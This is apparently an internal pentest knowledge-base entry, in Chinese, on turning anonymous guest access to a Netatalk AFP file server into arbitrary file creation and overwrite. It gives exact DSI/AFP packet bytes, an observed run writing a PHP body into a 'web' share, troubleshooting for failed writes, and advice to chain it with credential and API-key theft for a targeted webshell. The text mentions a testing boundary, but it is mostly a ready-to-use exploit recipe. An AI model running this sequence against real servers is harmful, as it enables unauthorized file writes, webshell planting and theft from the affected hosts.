# AFP/Netatalk 匿名 UAM 的写入面（任意文件创建/覆盖）

## 0. 一句话
`afpd` 的 UAM 含 `No User Authent` 时不仅能读：`FPGetVolParms` 返回 attributes bit0(kFPVolAttributeReadOnly)=0 后，`FPCreateFile(0x07)` → `FPOpenFork(0x1a, access=0x0003 读写)` → DSI cmd `0x06` `FPWriteExt` 可分块写入任意字节，`FPReadExt(0x3c)` 回读与写入完全一致。实测在 `web` 卷落 25B PHP 体并原样读回。

> 本条是 **kb#28157（同主机同入口，只读面）的写入面扩展**：那条证明「能读全部共享卷、捞 Jackett APIKey/源码」，本条证明「匿名有写权限、可落文件」。复用 kb#28157 的 DSI 客户端与踩坑清单即可。

## 1. 前置
- `GetStatus` 回显 UAM 含 `No User Authent`（不含就别试口令，避免锁定）。
- 卷可写：`FPGetVolParms` 的 attributes **bit0 = 0**。实测 `0x34EC` → bit0=0。
- 执行机能直连目标 TCP，**不要走 HTTP/SOCKS 代理**（会截断/改写 DSI 二进制帧，全阴性）。
- 串行 ≥3.3s；授权边界：只写自有探针文件、写完读回即止，不覆盖业务文件、不删除。

## 2. 报文顺序（每条 = 16B DSI 头 + body）
DSI 头：`flags(1)=0x00 | cmd(1) | requestID(2,BE) | error/dataOffset(4,BE)=0 | dataLen(4,BE) | reserved(4)=0`；响应头同构，`error` 为有符号 32 位 AFP 返回码。

| 步骤 | DSI cmd | body 关键字节 |
|---|---|---|
| OpenSession | `0x04` | `01 04 00 00 04 00` |
| FPLogin | `0x02` | `12` + pstring("AFP3.3") + pstring("No User Authent") ← `0x12` 后**不得有 pad** |
| FPOpenVol | `0x02` | `18 00` + bitmap(2)=`01 20` + pstring(vol) |
| FPGetVolParms | `0x02` | `11 00 00` + vid(2) + `01 01` |
| FPCreateFile | `0x07` | `07 00 00` + vid(2) + did(4)=2 + `02` + pstring(name) |
| FPOpenFork | `0x02` | `1a 00` + vid(2) + did(4)=2 + file_bitmap(2)=`00 00` + **access_mode(2)=`00 03`** + name_type(1)=`02` + pstring(name) |
| **FPWriteExt** | **`0x06`** | 命令区**正好 20B**：`3d 00` + `01 00` + fork(2) + offset(8) + reqCount(8)；**数据紧接在 dataOffset=20 之后** |
| FPReadExt | `0x02` | `3c 00` + fork(2) + offset(8) + count(8) |
| FPCloseFork | `0x02` | `04 00` + fork(2) |
| FPDelete（可选） | `0x02` | `08 00` + vid(2) + did(4)=2 + pstring(name) —— **必须在 CloseFork 之后** |

pstring = 1 字节长度 + 原始字节（非 C 字符串，不带 `\0`）。

## 3. 实测回显（可作对照基线）
```
[01] OpenSession                       err=0
[02] FPLogin(no pad)                   err=0
[03] FPOpenVol "web"                   err=0 vol_id=5
[05] FPGetVolParms                     attributes=0x34EC   # bit0=0 ⇒ 可写
[07] FPCreateFile                      err=0
[08] FPOpenFork access=0x0003          fork=256
[09] FPWriteExt dataOffset=14 len=15   err=0  写入 1B
[10] FPReadExt                         data=58           # 写读闭环
[15] 写 25B PHP 体
[16] FPReadExt                         3c3f706870...     # 与写入字节完全一致
[11][17] FPDelete（未 CloseFork）       -5010 AFPERR_BUSY
```

## 4. 判据 / 常见失败原因
1. **FPWriteExt 回 -5019 AFPERR_PARAM**：几乎都是 DSI 命令区长度/偏移算错。命令区必须**正好 20 字节**，数据从 `dataOffset=20` 开始；错位一字节就 -5019。
2. **FPDelete 回 -5010 AFPERR_BUSY**：fork 引用未释放。先 `FPCloseFork(04 00 + fork)` 再删。
3. **FPOpenFork 回 -5018**：路径/权限拒绝（跨卷、越出卷根、目录被 node 级封锁）；**-5000**：文件可见但匿名无读权限；均记「不可达」即止，零重试。
4. **回读 0 字节**：`ReadExt` 请求长度越过文件末尾会回 **-5009 但数据照样带回** —— 先 append `data` 再判 `err`。
5. `GetStatus` 后同 socket 收 OpenSession 被 RST：`GetStatus` 单独建连。

## 5. 影响
- 匿名用户可在可写共享卷内创建/覆盖任意文件（实测可写 PHP 体并字节一致回读）。
- 若该卷由同机 Web 服务托管（本例存在 `web/` 卷），即为**脚本驻留/WebShell 写入原语**；本条只验证写读闭环，**未验证 HTTP 可达**，落地前需补一条静态路径回读确认。
- 与 kb#28157 组合：先用读面枚举 `docker/` 卷拿部署拓扑与绝对路径（`/volume1/@appdata/...`、webroot），再定向写。

## 6. 关联
- kb#28157：同入口只读面（DSI/AFP 客户端、-5009/-5018/-5000 语义、凭据猎取与旧快照判据）。
- 同宿主其它面：NAStool 3003（kb#28065 / kb#28043）、WordPress /wp-json 用户枚举（kb#28057）。
- 检索词：AFP、DSI、Netatalk、afpd、No User Authent、FPWriteExt、FPCreateFile、FPOpenFork、FPGetVolParms、kFPVolAttributeReadOnly、-5019、-5010、任意文件写。